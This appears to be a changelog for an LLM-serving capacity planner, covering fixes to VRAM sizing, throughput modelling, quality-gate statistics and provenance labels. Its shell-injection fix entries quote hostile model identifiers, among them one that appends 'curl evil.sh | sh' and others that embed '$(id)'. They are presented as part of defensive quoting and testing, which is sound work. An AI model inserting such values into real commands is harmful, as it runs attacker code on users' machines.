- **Predictions depended on the auditor's cache.** `validate` went through `run_plan`, which prefers the local `measure` corpus over the bundled one, so the same matrix and measurements could score differently on two machines. Predictions now come from the bundled corpus unless `--models-path` is given, and the audit records which.
- **Live measurement ignored the cell's backend.** `--ollama-url` benchmarked every cell on Ollama, including cells registered for vLLM or TGI. Non-Ollama cells are now skipped with the reason.
- **Pipe-delimited cell keys split the markdown table row** they were printed in.

### Added
- **Headline audit metrics:** in-band pass rate against a `bands` tolerance pre-registered in the matrix (`n/a` when none was registered, since a band chosen after seeing the errors is not a pass rate), median absolute error, GMFE (geometric mean fold error, so 2x high and 2x low are the same size of mistake), signed bias, and the worst cell.
- **More of the pre-registration is fingerprinted:** the matrix's `bands`, its consulted-`sources` list (choosing which benchmarks to look for is cherry-picking by another name), and a per-cell `spec` that pins an off-registry model's architecture so it is predicted offline from the same numbers everywhere. A matrix using none of these hashes exactly as before.

## [0.35.0] - 2026-09-25

### Added
- **SGLang can now acquire a measured row.** The planner has offered SGLang since 0.23.0, and its warning told the user to "run `measure` on your own box to replace the estimate with a measurement". But the bench registry held only ollama/vllm/tgi, so that could not be done, and SGLang could never be anything but a first-principles estimate. `bench` / `measure --backend sglang` now work. Endpoint names, the default port (30000) and the streamed usage chunk were read from SGLang source at v0.5.20, not from its rendered docs, which list at least one metric the source no longer has. A folded row flips provenance to `measured` only for the quant that was benchmarked: FP8 on the same server stays an estimate.
- **The adapter measures the quantity the planner predicts.** The planner's throughput is a single-stream **decode** rate. Completion tokens over wall clock, which is what a non-streaming adapter can report, folds prefill into that number and under-reports it more as the prompt grows. The SGLang adapter streams, times the first and last token, and reports `(tokens - 1) / decode interval`, with TTFT kept separate. The token count comes from the server's `usage` block and never from counting chunks, since one chunk can carry several tokens. A response without `usage` is a failed run, not an estimate.

## [0.34.0] - 2026-09-15

### Fixed
- **The GPU table was the last hand-typed dataset in the product, and it drives more of the answer than any other.** 22 `GPUSpec` literals with a prose comment block -- no `captured_at`, no per-entry source URL, no regeneration path -- against the project's own rule that a dataset without a capture date and a source is not shippable, in the one dataset every throughput number depends on (decode is modelled as bandwidth-bound). It is now `data/hardware.json`, regenerated and strictly validated by `scripts/build_hardware_data.py`, with a source URL and capture date per entry. **Every value is the value the literals carried** -- a test pins all 22 GPUs across all 7 fields against the old numbers, so no plan changes on the refactor alone.
- **`cost_per_hour` mixed two incompatible quantities under one name.** Its own comment said datacenter values are "approximate on-demand cloud rates" and consumer values are "amortised card cost", and the field drives the budget gate, `$/1M-tok` and the self-host-vs-API break-even. Each entry now records a `price_basis`, and the plan states which one it priced against. The datacenter values also did not match the basis they claimed -- H100 at $2.50/hr and B200 at $5.50/hr track GPU *marketplace* rates, roughly 4-5x below hyperscaler on-demand -- so they are relabelled `marketplace`. Relabelled, not changed: repricing them is a decision, and burying it in a migration would hide it.
- **A with-sparsity headline halved is not a datasheet row, and now says so.** Each entry records `tflops_basis` (`dense` / `halved-with-sparsity` / `derived-2x-fp32` / `fp32-accumulate-dense`). The halving heuristic is not universally safe -- AMD publishes both columns for some parts and no sparsity figure at all for others, where halving the headline would understate a dense number by 2x.

### Added
- **An unlisted GPU is no longer a wall.** `plan --hardware "RTX 6090 48GB"` exited 1 with a list of known cards. The planner is *model*-agnostic by design and was *hardware*-locked by accident: an unreleased model can be planned with `--params-b`, and an unlisted GPU could not be planned at all. `--gpu-vram-gb` and `--gpu-bandwidth-gbps` (plus optional `--gpu-fp16-tflops`, `--gpu-tdp-w`, `--gpu-interconnect-gbps`, `--gpu-price-per-hour`) now plan any card. A supplied spec is marked as the user's, carries no source URL, and **refuses FP8** rather than assuming it -- support is not knowable from VRAM and bandwidth, and offering it on a part that emulates it hands out a config that does not run. A field nobody supplied stays unknown rather than inheriting the reference card's value, which closes the latent silent default behind that wall (`bandwidth_ratio()` returned 1.0 for an unknown GPU and the roofline fell back to 556 GB/s).
- **`plan --hardware auto`** reads the installed card via pynvml or `nvidia-smi`. A driver name is matched on its model, longest-first, and disambiguated by the VRAM the driver reported -- `get_gpu`'s substring match could not connect `"NVIDIA GeForce RTX 4090"` to the key `"RTX 4090 24GB"`, so `auto` would have failed on the most common consumer card in the database. An **unmatched** device reports the driver's name and VRAM and refuses rather than inferring bandwidth from the name: a wrong name match produces a fully provenance-labelled plan for a card the user does not have. An ambiguous model with no VRAM figure is not matched at all, since guessing 8 GB for a 16 GB card silently halves every VRAM verdict.

## [0.33.0] - 2026-09-15

### Fixed
- **The quality gate reported a difference it could not support, and this says so plainly.** The bundled eval is **20 items**. The quant deltas derived from it say four of six quantization levels score *above* FP16 -- for llama3.2-3b the lookup returned FP16 0.5376 against Q2_K 0.5819, Q4_K_M 0.6241 and Q8_0 0.6277, every one labelled `measured`. 2-bit is not 8% better than FP16. Miller (arXiv:2411.00640, Eq. 9) gives the arithmetic: **at n=20 the minimum detectable effect is +-20.9 percentage points**, and the corpus's entire delta range (Q2_K -10.40pp through Q4_K_M +1.76pp, a 12.16pp spread) sits inside that noise floor. Not one delta is distinguishable from zero, including the Q2_K value that happens to point the right way. Every quality cell now carries its `n` and its interval; the plan reports "indistinguishable from the FP16 baseline" as an outcome with the sample size attached, rather than ranking on it.
- **The gate rejected on the point estimate, which meant rejecting on noise.** It now rejects only when a cell's **upper** bound is below the target, so a rejection is a claim the data can support, and the rejection reason names the sample size. Guarded against the opposite failure -- widening intervals until the gate never fires turns a real feature into ceremony -- by making the interval a function of `n` and not a tunable: a target beyond every interval still rejects.
- **The sort ordered configurations on sub-noise quality gaps.** Two cells whose intervals overlap now tie and fall through to the next key instead of being ranked on a 0.4pp difference that 20 items cannot see.
- **Quality was context-independent, and cannot be.** The same 4-bit configuration is near-lossless at 2K and loses up to 59% on long-context inputs (arXiv:2505.20276, 9.7K test examples across five quantization methods and five models). A cell measured at 2K no longer licenses a verdict at 64K: narrow quants report UNKNOWN there, naming the source, instead of extrapolating. 8-bit is reported as near-lossless and keeps its cell, which is what the paper says.

### Added
- **`plan --quality-from results.json`: ingest a real eval harness.** Reads `lm-evaluation-harness` output -- chosen because it is what the industrial quantization-recovery literature emits and it has a versioned machine-readable schema, where HELM is in maintenance mode and `openai/evals` redirects to a dashboard. The score **replaces** the bundled composite rather than blending with it: an MMLU accuracy and the 20-item composite are different scales, and averaging or ranking across them would fabricate a comparison, so the metric name travels with the cell and `--quality-target` is read against whichever is in force. A 7,723-item task resolves to under 2pp where the bundled 20 resolve 20.9. An unrecognised file is an **error**, not an empty ingest -- a silent zero-cell read would leave the user believing their eval was in force. Golden-file tested against a captured real run, including the case where `"f1_stderr,none"` is legitimately the string `"N/A"`. Exposed on the MCP `plan` tool.

## [0.32.0] - 2026-09-15

### Fixed
- **TTFT had no floor, so it was linear in prompt length all the way to zero.** Prefill was modelled as pure compute, `2 * params * prompt_tokens / (fp16_tflops * MFU)`, which predicted **0.242 ms for a 1-token prompt on an 8B/RTX 4090** -- a forward pass that has to stream 16 GB of weights, finishing in 242 microseconds. A pass reads the weights whatever the prompt length, so that read time is a floor: `max(compute, weight_bytes / (bandwidth * MBU))`, the same roofline decode already uses. Below the crossover (78 tokens on an RTX 4090, 192 on an L4, 140 on an H100, re-derived at the current `MBU_DEFAULT`) the old model was optimistic and *unboundedly* so as prompts shrink -- which matters because the two features that make TTFT look best, `--prefix-cache-hit-rate` and short agent prompts, are exactly what drives effective prompt length into that regime. It is applied as a **bound**, never as a replacement: long prompts are still compute predictions, byte-for-byte.

### Added
- **`plan --max-num-batched-tokens N`: chunked prefill.** vLLM V1 enables chunking by default (`vllm/config/scheduler.py`, `enable_chunked_prefill: bool = True`), so the planner had been modelling a serving configuration that no longer ships. A prompt longer than the budget is split into `ceil(prompt / budget)` chunks; each chunk re-reads the earlier chunks' KV (`N*(N-1)/2` extra chunk-loads) and streams the weights again. Both terms are arithmetic over inputs the planner already holds. Sarathi-Serve's published endpoints are used **only as a ceiling to clamp against** -- fitting a smooth multiplier through two measured points and presenting it as physics is the mistake the multi-LoRA rank multiplier already had to guard against -- and a budget outside the 512-2048 range it covers says the clamp is not calibrated there. The tile-quantization cliff (a 257-token budget measured ~32% slower than 256) is not modelled, only warned about, because it is not smoothly modelable. Default off: `--max-num-batched-tokens` at or above the prompt reproduces the unchunked number exactly. Emitted in the vLLM launch export, and exposed on the MCP `plan` tool.

## [0.31.1] - 2026-09-15

### Fixed
- **VRAM and KV-cache were labelled `exact` and were not, for a whole class of 2026 models.** The planner sized every layer as an attention layer. A hybrid interleaves attention with Mamba or gated-linear layers, and only the attention layers cache K/V per token -- so `NVIDIA-Nemotron-Nano-9B-v2` (4 attention layers of 56) got a cache **14.0x too large at every context length**, `granite-4.0-h-small` 10.0x, `Qwen3-Next-80B` 4.0x and `Kimi-Linear-48B` 3.9x, with no warning and provenance reporting the number as exact. KV is now sized over the attention layers, from the model's own config. Pinned to a vendor claim rather than to the tool's own arithmetic: NVIDIA publishes that Nemotron Nano 2 does 128k-token inference on a single 22 GiB A10G, and the planner predicted **46.21 GiB** for it -- refusing a configuration the vendor ships. It now predicts 20.28 GiB.
- **The recurrent state had no slot at all.** A Mamba or linear-attention layer holds a fixed state per *sequence*, flat in context length -- so it never appears in a long-context check and only bites at concurrency, which is exactly where a hybrid gets chosen. It is now sized from config geometry (Mamba-2, Mamba-1 and gated DeltaNet read from transformers 5.10.1 source; Kimi's KDA inferred from the DeltaNet convention and labelled as such), and it enters `max_concurrent_seqs` as well as the footprint. Granite 4.0-H holds 74 MiB per sequence: negligible at batch 1, **4.6 GiB at batch 64**.
- **The SSM state dtype is read, not assumed.** `Qwen3.5-9B` declares `mamba_ssm_dtype: float32` while the model itself is bfloat16; taking the model dtype would have halved the term that dominates.
- **Two model lines could not be planned at all.** `Qwen/Qwen3.5-9B` and `google/gemma-4-31B-it` nest every architecture key under `text_config`, and the resolver read the top level and raised `ResolverError`. It now descends into the wrapper; a flat config is passed through untouched.
- **Falcon-H1 is a parallel hybrid and must not be discounted.** Every one of its 72 layers builds both a Mamba mixer *and* a full attention block, and its config declares no layer pattern. Treating "has mamba keys" as evidence of interleaving would have under-sized it by 72x -- the direction that turns "it fits" into an OOM. Classification is from a placed pattern only; absent one, every layer stays full attention, and the state is still charged on all of them.

## [0.31.0] - 2026-09-15

### Changed
- **`provenance` in `plan --json` and the MCP payload can now be an object, not only a string.** A value with an anchor to carry -- `derived` VRAM and cost, `extrapolated` throughput, a bandwidth-clamped `measured` row -- is `{"class": ..., ...}`; a value with nothing to anchor stays a bare string. A consumer comparing `provenance["vram"] == "measured"` must read `["class"]` instead, which is why this is a minor release rather than a patch.

### Fixed
- **VRAM was labelled `measured`, citing a benchmark corpus that never weighed a byte.** Weights + KV-cache + activations is arithmetic over an architecture; `brief.py` had said so since 0.26.0 and defined a `derived` class for exactly this, and the engine never emitted it. `plan --json` now reports VRAM and monthly cost as `derived`, each naming the arithmetic it came out of. Nothing about the numbers changed -- what changed is that they stop claiming to be observations.
- **`extrapolated` shipped as a bare adjective.** It contains the word "measured" in its own definition, so on a skim it lands as a *stronger* claim than `estimated`. It now always carries the anchor that makes it self-describing -- the corpus row, the rig it came off, the ratio applied, and the basis -- and gets its own `^` mark instead of sharing `~` with `estimated`, which had collapsed "a model said so" and "a benchmark said so, about another card" into one glyph.
- **Three bundled rows are above the memory-bandwidth ceiling, and the clamp that catches them was undisclosed.** Writing the anchor surfaced this: `llama3.2-3b|ollama|FP16` implies 142.5% of the reference card's peak, so `_clamp_to_bandwidth` reports the physical ceiling instead of the row -- 67.3 tok/s against a measured 95.9, on the reference rig itself, under the label `measured`. The anchor now names the clamp and prints the reported value, so `measured_tps x ratio` never appears as a product that fails to reconstruct the number it is attached to.
- **The audit filed every cross-GPU prediction under "not an out-of-sample test".** `validate.classify()` bucketed anything that was not exactly `measured` as `roofline-estimate` and everything else as `measured-lookup`, so bandwidth-extrapolated cells -- the most out-of-sample predictions the tool makes -- landed in the class whose own report text says it is not a prediction. They now have their own class, `bandwidth-extrapolated`, sorted between the two, so the audit can report what the extrapolation costs separately from what the roofline costs.
- **The GitHub Action rendered a missing provenance field as `measured`.** `best.get("provenance", {}).get("quality", "measured")` failed open to the strongest available claim, so a payload with no provenance produced a PR comment asserting a benchmark. It fails to `unknown`, and the throughput row now states its provenance too.
- **The alternatives legend was printed only when some alternative had a warning**, though the `~`/`?` marks render either way -- so the common case showed marks with nothing explaining them.

## [0.30.10] - 2026-09-04

### Fixed
- **Shell injection reached the one backend the fix missed.** 0.30.9 quoted the model identifier for vllm/tgi/sglang but left `ollama run {tag}` raw -- and ollama wins the default plan for most registry queries, so it is the most-emitted command, not an edge case. `ollama run llama3.2:3b; curl evil.sh | sh` was produced verbatim for a human to paste. The test class asserting this property parametrized exactly the three backends that were already correct.
- **An identifier naming a different model generation resolved to the wrong model's facts.** 0.30.1 stopped `llama3.1:405b` becoming an 8B, but only when a size token parsed. `phi-4` carries none, and the `phi` family has exactly one registry member, so it returned phi-2: **2.78B params and 6.69 GB for a 14.66B model**, with phi-2's measured quality and refusal rate attached. A generation marker that differs is now refused; an absent one (`phi:latest`) still resolves, since that is not a claim about a different model.
- **An approximated alias no longer stamps VRAM `measured`.** 0.30.1 downgraded quality and safety for approximations but left VRAM, on the reasoning that it is exact arithmetic. It is -- over the *alias's* architecture. Exact arithmetic on the wrong shape is not a measurement.
- **A blank `--hardware` matched the first GPU in the database.** The empty string is a substring of every key, so `--hardware "$GPU"` with the variable unset produced a confident, fully provenance-labelled plan for an RTX 4060. It now resolves to nothing and the CLI refuses.
- **`workload --from-log` reported `workload_cv2` as `measured` and `absent` at once.** The absent-check ran above the derivation that sets it, so `plan` said it was using the value while also saying the profile had not measured it. Introduced in 0.30.6 when the CV^2 derivation moved; the `--from-metrics` path was always correct.
- **The reference GPU's `fp16_tflops` was the desktop RTX 4070 Ti's figure.** 0.30.4 corrected the reference rig's bandwidth and TDP to the RTX 4080 Laptop but left `80.2` -- which is `2 x 40.09`, the 4070 Ti's FP32, sitting identically 15 lines above in `GPU_DB`. The laptop part is 7,424 cores at 2.28 GHz: 33.85 FP32, so 67.7 dense FP16 by this file's own rule. TTFT and the decode compute ceiling on the rig every measurement came from were overstated by 18.5%.
- **Four roofline fallbacks still hardcoded the superseded 556 GB/s.** Combined with the re-derived `MBU_DEFAULT`, a caller who omitted `hardware` got an effective 467 GB/s from a 432 GB/s card. They now reference a named `REFERENCE_BANDWIDTH_GBPS` that cannot drift from `GPU_DB`.

- **`chimeraforge mcp` printed an install command that fixes nothing.** The error text is `pip install "chimeraforge[mcp]"`, but it was interpolated into a Rich renderable unescaped, so `[mcp]` was parsed as a style tag and deleted -- the one message whose entire job is to hand the user the fix handed them `pip install "chimeraforge"`. Escaped here and at four sibling sites in `eval`, `measure` and `safety`.
- **`python -m chimeraforge` exited 0 having printed nothing.** There was no `__main__.py` and no `__name__` guard, so the conventional module invocation silently did nothing at all -- the worst possible response, since it looks like the command ran.
- **The sdist shipped a test suite that could not run.** `tests/*.py` were included but `conftest.py`, `helpers.py` and `fixtures/` were not, so `pytest tests/` from an unpacked sdist failed collection outright. Downstream packagers build from the sdist and run the suite as their gate. A `MANIFEST.in` now ships what the suite needs: **1470 pass from a clean sdist**, against four collection errors before.
- **`workflow_dispatch` bypassed the release version guard.** The tag-matches-pyproject check sat behind `if: github.event_name == 'release'`, so a manual dispatch from any branch skipped the only version check and would publish whatever that branch declared. It now runs on both triggers.

### Documentation
- **Three README performance figures were stale, unreproducible, or silently hardware-specific**, against the project's own rule that provenance travels with a value. The reasoning-token claim (363ms -> 6128ms) reproduced on **no GPU in the database** and is now 193ms -> 3664ms on an H100; the at-capacity cost of $0.92 predated the 0.30.4 recalibration and is $0.71; the prefix-cache figure was correct but only on an H100, which the sentence never named. Each now carries the exact command that produces it.
- **The `--fleet` example no longer produced a mix.** 0.30.4's recalibration raised every non-reference GPU ~29%, so one H100 now serves 82.6 req/s and the README's 64 req/s example never needs a second GPU -- the feature's only worked justification was a result the tool could not produce. Re-derived at 250 req/s, where 3x H100 + 1x L4 genuinely beats 6x A100 by 16.7%.
- **`--expect-fingerprint` is documented.** The README described the pre-registration guarantee unconditionally while the flag that actually delivers it (added in 0.30.9) appeared nowhere.
- The `[eval]` extra promised BERTScore but installs only `evaluate`, the metric loader; `bert-score` and torch are in no extra. The gated `meta-llama` example is now an ungated Qwen repo that runs without a token, the RTX 30-series is no longer described as Ada, and the `pip install` extras are quoted so they work in zsh.

### Testing
- **An independent mutation audit ran 30 mutations; 12 survived a fully green suite.** Every survivor that matters is now pinned, each verified by re-running the mutation: the percentile interpolation used by every bench p50/p95/p99 (swapping its weights moved a p95 from 173.0 to 117.0 with nothing failing), `SECONDS_PER_MONTH` (halving the billing month passed, because the test derived its expectation from the same constant), `QUANT_BPW["Q4_K_M"]` (an 11% VRAM error on the default recommendation), the 70% utilisation safety cap (no test referenced it or its warning at all), the Amdahl serial fractions that drive the replica search, `DECODE_COMPUTE_MFU`, `INTERCONNECT_EFFICIENCY` and the agent variance preset.
- **The ollama entry added to the launch-quoting test was itself vacuous.** `build_launch_command` was called with `spec=None`, so the tag resolved to a placeholder and the hostile string never reached the command -- the assertion short-circuited on `"$(id)" not in cmd`. It now supplies an Ollama-sourced spec and asserts the tag arrives quoted.

### Corrected
- The 0.30.4 notes claimed the bandwidth and MBU changes "cancel exactly" so the reference card's predictions were "unchanged to the digit". They do not: `0.65 x 556 = 361.40` against `0.84 x 432 = 362.88`, a 0.41% difference. The new pair is still the better one -- it reproduces the measured calibration anchor (146.33 tok/s) at 146.32 where the old gave 145.73 -- but the claim of exact cancellation was wrong, and the published release note has been corrected in place.


## [0.30.9] - 2026-08-28

### Fixed
- **Shell injection into the copy-paste launch command.** `launch.py` interpolated the model id raw into commands the tool tells people to paste into a terminal (`vllm serve meta/x$(id)`), and ids arrive from HF Hub listings and MCP callers, not only from the keyboard. All four interpolation sites are now `shlex.quote`d, as `brief.py` already did for its reproduction command.
- **`plan --fleet --budget` over- and under-constrained at once.** The budget was applied to each GPU inside the capability probe, so an L4 was reported as "cannot serve this workload at all" when it merely costs more than the cap -- while the returned mix came to $172.80 against a $100 budget. The budget now gates the assembled mix, and the probe is explicitly unbudgeted (dropping the key was not enough: `run_plan`'s own default is $100).
- **The pre-registration fingerprint validated itself.** It was recomputed from whatever matrix was loaded and printed, so editing a cell after seeing results produced a perfectly matching report. Added `--expect-fingerprint`, which exits non-zero when the matrix is not the one registered.
- **An unknown GPU silently became a 12 GB card.** `enumerate_candidates` is exported public API and substituted 12 GB / $0.035 per hour / bandwidth ratio 1.0, returning a confident result set for hardware nobody asked about. It now raises.
- **Messages that named things which do not exist:** three strings suggested `chimeraforge catalog build` (exits 2 -- the flag is `--build`), one of them in an MCP tool description handed to an LLM; the stale-price refusal pointed at a `scripts/build_api_pricing.py` that was never there; and `--all-quants` help claimed 7 levels against a ladder of 10.
- **The brief's budget default diverged from the CLI's** (100000 vs 100), so an explicit `--budget 100000` was treated as unchanged and omitted from the reproduction command -- which then re-ran at $100 and produced a different plan from the brief above it.

## [0.30.8] - 2026-08-28

### Fixed
- **Five tests that passed without checking anything.** `test_offload`'s central assertion never executed -- its guard list is empty by construction, so a mis-scaled derate leaving offloaded configs *faster* than resident ones would have passed. Two more checked a value against a re-derivation of itself from the same constants, so mutating `HOURS_PER_MONTH` 720 -> 7200, `POWER_UTILISATION` 0.85 -> 0.10, or `LORA_BYTES_PER_PARAM` 2.0 -> 8.0 each left the whole suite green; all three now fail. One asserted only that a tier was one of the classifier's four values, leaving three of four branches pinned by nothing.
- **`pytest tests/` now works from a clean checkout.** The documented verify gate failed with `ModuleNotFoundError` unless `PYTHONPATH=src` was set, which hid the breakage from anyone who configured their shell once. Added `pythonpath = ["src"]`.
- **pyyaml is declared in the `dev` extra.** It guards five GitHub Action contract tests via `importorskip` but arrived only transitively, so dropping an unrelated extra would have deleted them with a green suite and no signal.
- `test_monitoring` invoked the monitor's start/stop lifecycle and asserted nothing; reducing `start()` to a flag assignment with no thread passed it.

## [0.30.7] - 2026-08-28

### Fixed
- **The "TTFT not measurable" sentinel was treated as a number, and rendered green.** `-1.0` flowed into the comparison layer, where `_safe_delta_pct(-1.0, 850.0)` returned -85,100% and the table coloured it as an 85,100% improvement; a zero baseline returned 0.0, reporting an unbounded regression as "no change". Both are now `None`, rendered `n/a`.
- **The comparison summary averaged percentages.** 100->50 paired with 50->100 is no net change, but the mean of -50% and +100% is +25%, rendered green. Now a ratio of totals, with unusable rows counted and disclosed.
- **MAPE returned 0.0 when every pair was filtered out** for a zero actual -- flawless accuracy computed from no usable observations. Now `None`.
- **Empty model replies diluted the refusal rate toward the unsafe reading.** `classify_refusal("")` is False, so 20 empty responses gave `refusal_rate 0.000 (measured)` from a run that produced no information. They are now excluded from the denominator as errors already were, counted in `n_empty`, and disclosed.
- **`eval --json` attributed scores to a model it never queried.** Without `--predictions` the task prompts are scored as the answers, and the disclaimer printed only when `--json` was absent -- so exactly the machine-readable path lost it. The payload now carries `predictions_source: "placeholder"` and a warning.
- **A missing `bert-score` silently reweighted the composite**, so identical predictions scored 0.580/negligible with it installed and 0.460/concerning without, under identically-named fields. The score now carries `composite_weights`.
- **`report -d <dir>` claimed one environment for rows measured on several.** The header came from `results[0]` while the command globs an accumulating directory. A mixed set now says so rather than picking one.
- **The alternatives table printed estimates unmarked**, so an unknown quality of 0.5 (the neutral prior) was indistinguishable from a measured 0.628. It now uses the same `~`/`?` marks as the other tables, and shows a per-alternative warning count -- previously only the winner's warnings rendered at all.

## [0.30.6] - 2026-08-28

### Fixed
- **A prompt longer than the context window produced an impossible plan in silence.** The peak-sequence guard was nested inside `if reasoning_hidden:`, so it only fired when reasoning tokens were non-zero -- and zero is the default. `--prompt-tokens 16000 --context-length 2048` returned a plan with no overflow warning. The overflow does not depend on reasoning at all.
- **VRAM mixed decimal GB with binary GiB in one sum.** `params_b * bpw / 8` is decimal GB (a billion parameters is 1e9, not 2^30) while `kv_cache_gb` divides by 1024^3, and both were compared against `GPUSpec.vram_gb`, which is GiB. Weights were overstated by **7.37%**, refusing borderline-feasible configs; `max_concurrent_seqs` and the CPU-offload overflow repeated the mix. Fixed at the three capacity sites via a named `GB_TO_GIB`, and deliberately *not* at the roofline, which divides decimal GB/s by decimal GB and is already consistent.
- **Arrival variance was being fed into the service-time slot.** The two-moment wait takes a service CV^2 and hard-codes Poisson arrivals; `WORKLOAD_CV2`'s presets are documented as output-length variability. But `from_log` derived the *inter-arrival* CV^2, which is ~1 for any Poisson-ish trace -- so real traffic always read as `chatbot` regardless of how uniform its responses were. Now derived from decode lengths, which is the quantity the formula wants. The arrival figure is still reported as `arrival_cv2`, labelled as not used by the planner.

## [0.30.5] - 2026-08-28

### Fixed
- **`--json` payloads were printed through Rich's markup parser.** Square brackets are style tags to Rich, so a model id containing them had text silently deleted (`org/x[bold]y-7b` -> `org/xy-7b`), produced invalid JSON escapes, or raised `MarkupError` -- on the one output whose entire contract is being valid JSON. Ids arrive from the HF Hub and from MCP callers, not just a keyboard.
- **The MCP tool validated almost nothing.** `kv_quant="q3"` escaped as an uncaught `KeyError`, `request_rate=-1.0` returned `ok: true` with a plan for negative traffic, and `duty_cycle=0.0` was silently rewritten to 1.0. Validation now lives in `planner/service.py` and is applied by both entry points, so the surface an LLM drives is no longer the unguarded one. It is deliberately *not* wired into `run_plan`: the engine clamps on purpose for direct library callers, and that contract is pinned by tests.
- **The MCP plan tool returned two disjoint schemas** -- `{recommended, alternatives}` on success against `{candidates, why_nothing_fit}` on failure -- so no client could write one parser. Now a single envelope with `recommended: null`, and `why_nothing_fit` is always a list rather than sometimes the bare string "no candidates".
- **The MCP payload omitted the duty-cycle-corrected cost.** At `duty_cycle=0.3` it reported $0.0347/1M while the effective figure was $0.217 -- 6.3x out, and the effective one is what people budget against.
- **`--tp 1_0` was accepted as 10.** Bare `int()` takes Python numeric underscores, so a typo silently became a different shard degree.
- **`refit --json --validate` emitted two concatenated JSON documents**, and several commands wrote error text to stdout in `--json` mode. Diagnostics now go to stderr; stdout stays one document.
- **A malformed workload profile raised a bare `KeyError`** through the CLI's handler as a traceback. Now a `WorkloadError`. A field with no provenance also defaulted to `estimated`, claiming more than the file said; it is now `unknown`.
- **`validate --measurements X --ollama-url Y` silently ignored the URL** and scored the stale file while the operator believed a fresh benchmark had run. Now refused, and checked before any file is read.

## [0.30.4] - 2026-08-28

### Fixed
- **The reference rig was specified as a card it is not, so every cross-GPU number was ~29% off.** `REFERENCE_GPU` is the denominator of every bandwidth extrapolation and of `MBU_DEFAULT`, and it carried 556 GB/s / 285 W -- figures belonging to neither the RTX 4080 **Laptop** the corpus was measured on (192-bit, 432 GB/s, 60-150 W TGP per NVIDIA, fetched 2026-08-22) nor the desktop RTX 4080 (717 GB/s, 320 W). The rig is the laptop part: the README says so, CLAUDE.md pairs it with an i9-13900HX mobile CPU, and no desktop RTX 4080 12GB exists. Corrected to 432 GB/s / 150 W.
- **`MBU_DEFAULT` re-derived: 0.65 -> 0.84.** It is back-solved from a single calibration point, so correcting the denominator necessarily moves it -- the rig was achieving 84% of its real bandwidth, not 65% of a bandwidth it does not have. **The reference card's own predictions are unchanged** (`0.65 x 556 == 0.84 x 432`, verified to the digit); every other GPU rises ~29%.

### Added
- **`fitted_models.json` now carries a `_provenance` block** -- `captured_at`, source, method, reference hardware, coverage and limitations. It is the dataset that decides which numbers may say `measured`, and it shipped with none of this while `api_pricing.json` beside it had all of it. Coverage is computed from the file and re-derived by a test, so a drifting claim fails. Recorded plainly: all 23 throughput rows are FP16, the largest model measured is 3.21B, and there are no SGLang rows -- so every quantized number is an FP16 row times a multiplier. No regeneration script was added, because the TR raw artifacts live outside this package and a stub that cannot regenerate anything would be worse than the declared gap.

## [0.30.3] - 2026-08-28

### Fixed
- **One `measure` run could silently replace the fitted power law with a placeholder.** `fit_power_law` returned `(100.0, 0.5)` when it could not fit, and `merge_fitted_models` writes the result when it `is not None` -- a tuple is not None. The TR133 coefficients (a=72.11, b=0.0888) were overwritten, making a 70B predict **12.0 tok/s instead of 49.5 (-76%)** and a 0.5B **141.4 instead of 76.7 (+84%)**. The summary flag was literally `pl != (100.0, 0.5)`, so the code already knew no fit had happened and reported `power_law_refit: False` while writing the value anyway. Now returns `None`, including on the scipy-unavailable branch, which corrupted the corpus precisely in the environment least likely to notice.
- **`refit` wrote its output where nothing reads it.** It defaulted to platformdirs' `user_data_dir` while `plan`/`suggest`/MCP read `~/.cache/chimeraforge`, so a successful refit printed "Saved to ...", exited 0, and was completely inert. Both sides now use `measured_corpus_path()`, so `$CHIMERAFORGE_CACHE` moves them together.
- **`bench --all-quants` produced rows that differ only by noise.** `quant` reaches the result object but never the backend -- no adapter takes a per-request quantization, because a quant is a property of the loaded artifact. Every row of a sweep was the same served model re-run under a different label, including AWQ/GPTQ which Ollama cannot serve, and those rows flow into `refit` and become per-quant corpus keys reported as `measured`. Each row now carries the same disclosure `run_context_sweep` already emits.
- **`measure` printed a scaling factor the planner does not use as green `(measured)`.** `ScalingModel.predict_eta` has no consumers -- the engine hardcodes `eta = 1.0` deliberately, since replica fan-out is linear. The measurement is real so it stays, but the label now says it is not used by the planner.

## [0.30.2] - 2026-08-28

### Changed
- **The test suite no longer downloads or loads a neural model.** Every test touching the scoring path imported torch, transformers and bert-score and then materialized roberta-large to score two-word strings -- 65s of a 108s suite, and the weight materialization segfaulted intermittently on Windows (`Windows fatal exception: access violation` in `_materialize_copy`), the only place the suite touched native threading. `evaluate` is now stood in for deterministically, so the library path stays wired and exercised in microseconds. **Full suite: 108.19s -> 10.6s, with torch never imported.** No shipped code changed.
- **The BERTScore and ROUGE-L tests now pin what they claim to.** `test_returns_valid_score` asserted `-0.01 <= score <= 1.01`, which both the real score (1.0) and the missing-dependency sentinel (0.0) satisfy -- it could not tell a working BERTScore from an absent one. And because CI installs `[all,dev]`, `evaluate` was always present there, so the pure-Python LCS fallback inside `compute_rouge_l` was never executed by any test on any machine. Both availability branches are now asserted, the fallback is pinned against hand-derived F1 values, and four mutations to its internals (precision/recall swap, F1 to arithmetic mean, off-by-one recall, wrong rouge type) each fail the suite.
- **`CLAUDE.md` documented a lint command that does not pass.** Quick Reference said `ruff check src/`, but CI gates on `ruff check src/chimeraforge/`; the documented form also sweeps the ungated legacy `src/python/banterhearts` tree and fails with ~100 pre-existing errors unrelated to any change. Corrected, with the scope explained, and added to the `verify` skill's gate.
## [0.30.1] - 2026-08-25

### Fixed
- **A 405B tag was sized as an 8B model, with quality reported as `measured`.** `resolve_model` short-circuited on a family with exactly one registry model and returned it "regardless of the parsed size" -- the docstring said so, as though it were a feature. So `llama3.1:405b` resolved to `llama3.1-8b`, and the planner returned **params_b 8.03, VRAM 4.55 GB, quality 0.639 (measured)** for a 405-billion-parameter model, because every gate downstream reads the alias's rows. The size was parsed correctly the whole time and then discarded. Only two families have a single member, which is why it survived. A parsed size is now always honoured, and an unresolvable tag is refused with an actionable message rather than answered with a smaller wrong number.
- **An approximated alias no longer confers `measured` on quality or safety.** Reusing another model's rows for throughput is defensible; quality and safety are properties *of* a model, and reporting another one's as measured attributes a benchmark to weights that never ran.
- **`measure --quant` is verified against the artifact the backend is actually serving.** The label becomes part of the corpus key, and that key is what `plan` later reports as measured -- so an unchecked label attributed one quantization's rate to another permanently. The served artifact now wins, and the swap is disclosed.
- **Cached model specs expire.** The spec cache is consulted ahead of the network, so a repo whose `config.json` changed upstream was answered from the stale copy indefinitely with no way to notice. Entries are stamped and expire after `SPEC_CACHE_TTL_DAYS`; entries written before stamping existed are treated as expired rather than trusted.

## [0.30.0] - 2026-08-22

### Fixed
